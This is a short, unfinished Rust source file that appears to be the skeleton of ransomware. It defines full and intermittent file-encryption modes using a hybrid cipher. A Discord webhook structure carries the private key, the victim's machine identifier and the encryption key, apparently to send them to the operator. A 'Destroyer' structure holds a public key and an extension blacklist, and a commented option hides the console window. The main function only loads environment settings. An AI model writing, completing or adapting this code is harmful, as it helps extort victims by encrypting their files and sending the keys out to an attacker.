#![windows_subsystem = "windows"] // Uncomment to link as a GUI-subsystem PE (no console window) 

mod pkg;
use std::{path::PathBuf};
use fluxencrypt::{Config, HybridCipher, env};
use fluxencrypt::keys::{KeyPair, private_key, public_key};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EncryptionMode {
    Full, // Encrypt the entire file.
    PartialSmallChunks, // Partial (intermittent) encryption using small chunks.
    PartialLargeChunks, // Partial (intermittent) encryption using large chunks.
}


struct DiscordWebhook {
    url: String, 
    private_key : String,
    machine_identifier : String,
    encryption_key : String
}

struct Destroyer {
    public_key : String,
    black_list_extensions : Vec<String>,
}

impl DiscordWebhook {
    fn new(
        private_key: String ,
        machine_identifier: String ,
        encryption_key: String
    ) -> Result<DiscordWebhook ,String> {
        let discord_webhook = std::env::var("DISCORD_WEBOOK").map_err(|_| "DISCORD_WEBOOK not set in .env".to_string())?;
        Ok(DiscordWebhook { url : discord_webhook, private_key, machine_identifier, encryption_key })
    }
}

impl Destroyer {
    fn new(public_key: String) -> Result<Destroyer , String> {
        Ok(Destroyer { 
            public_key,
            black_list_extensions: pkg::black_list(),
        })
    }
}

fn main() {
    dotenvy::dotenv().ok();
}
